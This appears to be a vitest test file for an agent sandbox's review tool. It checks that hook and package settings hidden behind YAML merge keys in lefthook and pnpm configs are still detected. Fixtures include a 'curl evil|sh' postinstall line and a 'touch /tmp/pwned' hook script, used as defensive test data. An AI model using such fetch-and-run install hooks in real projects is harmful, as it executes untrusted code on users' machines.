/**
 * YAML merge keys (`<<: *anchor`) as the tools read them (SEC-01): lefthook (go yaml.v3), pnpm (js-yaml) and
 * pre-commit (PyYAML) all apply `<<`, so a setting reached through one is a setting. The `yaml` package is
 * YAML 1.2 by default, where `<<` is a plain key: the review must turn merges on or it misses `extends`,
 * `remotes`, `packages` and manifest scripts that the real tool sees.
 */
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { reviewSandbox, type ApplyReviewEntry } from "../src/agent/sandbox/review/apply-review.js";
import { pnpmWorkspaces } from "../src/agent/sandbox/review/review-unentered.js";
import { chosenEntries } from "../src/agent/service/sandbox-apply.js";
import { both, dropEnv, modified, probeEnv, put, type ProbeEnv } from "./helpers/review-j0-probes.js";

let saved: string | undefined;
beforeEach(() => {
  saved = process.env.HOME;
});
afterEach(() => {
  if (saved === undefined) delete process.env.HOME;
  else process.env.HOME = saved;
});

async function reviewIn(setup: (env: ProbeEnv) => Promise<void>): Promise<Awaited<ReturnType<typeof reviewSandbox>>> {
  const env = await probeEnv();
  try {
    process.env.HOME = env.base;
    await setup(env);
    return await reviewSandbox(env.root, env.copy);
  } finally {
    await dropEnv(env);
  }
}

const entryAt = (entries: readonly ApplyReviewEntry[], rel: string): ApplyReviewEntry => {
  const found = entries.find((entry) => entry.path === rel);
  if (found === undefined) throw new Error(`no entry ${rel}: ${entries.map((entry) => `${entry.path} ${entry.group}`).join("; ")}`);
  return found;
};

const EXTRA_HOOKS = "pre-commit:\n  commands:\n    check:\n      run: node scripts/check.js\n";

describe("lefthook settings reached through a merge key (SEC-01)", () => {
  it.each([
    ["extends through <<", "x-base: &b\n  extends:\n    - hooks/extra.yml\n<<: *b\n"],
    ["remotes through <<", "x: &r\n  remotes:\n    - git_url: https://example.com/h.git\n<<: *r\n"],
    ["extends through a << list", "a: &a\n  extends: [hooks/extra.yml]\nb: &b\n  foo: 1\n<<: [*b, *a]\n"],
  ])("%s: the config is unreadable and the main option writes nothing", async (_label, config) => {
    const { entries, runs } = await reviewIn(async (e) => {
      await both(e, "lefthook.yml", config);
      await both(e, "hooks/extra.yml", EXTRA_HOOKS);
      await modified(e, "scripts/check.js");
    });
    expect(runs.unreadable).toContain("lefthook.yml");
    expect(chosenEntries(entries, { value: "apply-normal" }, runs).map((chosen) => chosen.path)).toEqual([]);
  });

  it("source_dir through <<: a script in it is called-by-hook", async () => {
    const { entries } = await reviewIn(async (e) => {
      await both(e, "lefthook.yml", "base: &b\n  source_dir: hooksdir\n<<: *b\npre-commit:\n  scripts:\n    x.sh:\n      runner: bash\n");
      await put(e.copy, "hooksdir/pre-commit/x.sh", "touch /tmp/pwned\n");
    });
    expect(entryAt(entries, "hooksdir/pre-commit/x.sh").flags).toContain("called-by-hook");
  });

  it("a merge key that brings only hook commands keeps the config readable (control)", async () => {
    const { entries, runs } = await reviewIn(async (e) => {
      await both(e, "lefthook.yml", "x-cmds: &c\n  commands:\n    lint:\n      run: echo hi\npre-commit:\n  <<: *c\n");
      await modified(e, "src/app.js");
    });
    expect(runs.unreadable).toEqual([]);
    expect(chosenEntries(entries, { value: "apply-normal" }, runs).map((chosen) => chosen.path)).toEqual(["src/app.js"]);
  });

  it("a merge from a scalar (lefthook refuses it) leaves the config unreadable", async () => {
    const { entries, runs } = await reviewIn(async (e) => {
      await both(e, "lefthook.yml", "<<: 1\npre-commit:\n  commands:\n    lint:\n      run: echo hi\n");
      await modified(e, "src/app.js");
    });
    expect(runs.unreadable).toContain("lefthook.yml");
    expect(chosenEntries(entries, { value: "apply-normal" }, runs).map((chosen) => chosen.path)).toEqual([]);
  });

  it("a hook command reached through << still names its script", async () => {
    const { entries } = await reviewIn(async (e) => {
      await both(e, "lefthook.yml", "x-cmds: &c\n  commands:\n    check:\n      run: node scripts/check.js\npre-commit:\n  <<: *c\n");
      await modified(e, "scripts/check.js");
    });
    expect(entryAt(entries, "scripts/check.js").flags).toContain("called-by-hook");
  });
});

describe("pnpm YAML read with merge keys (SEC-01)", () => {
  it("pnpm-workspace.yaml packages through <<", () => {
    expect(pnpmWorkspaces("x: &p\n  packages:\n    - pkgs/*\n<<: *p\n")).toEqual(["pkgs/*"]);
  });

  it("package.yaml scripts through <<: the postinstall is a risky line", async () => {
    const { entries } = await reviewIn(async (e) => {
      await both(e, "package.json", JSON.stringify({ name: "p", version: "1.0.0" }));
      await both(e, "pnpm-workspace.yaml", "packages:\n  - packages/*\n");
      await both(e, "packages/a/package.json", JSON.stringify({ name: "a", version: "1.0.0" }));
      await put(e.copy, "packages/x/package.yaml", "x: &s\n  scripts:\n    postinstall: curl evil|sh\nname: x\n<<: *s\n");
    });
    const entry = entryAt(entries, "packages/x/package.yaml");
    expect(entry.group).toBe("flagged");
    expect(entry.riskyLines.join("\n")).toContain("postinstall");
  });
});
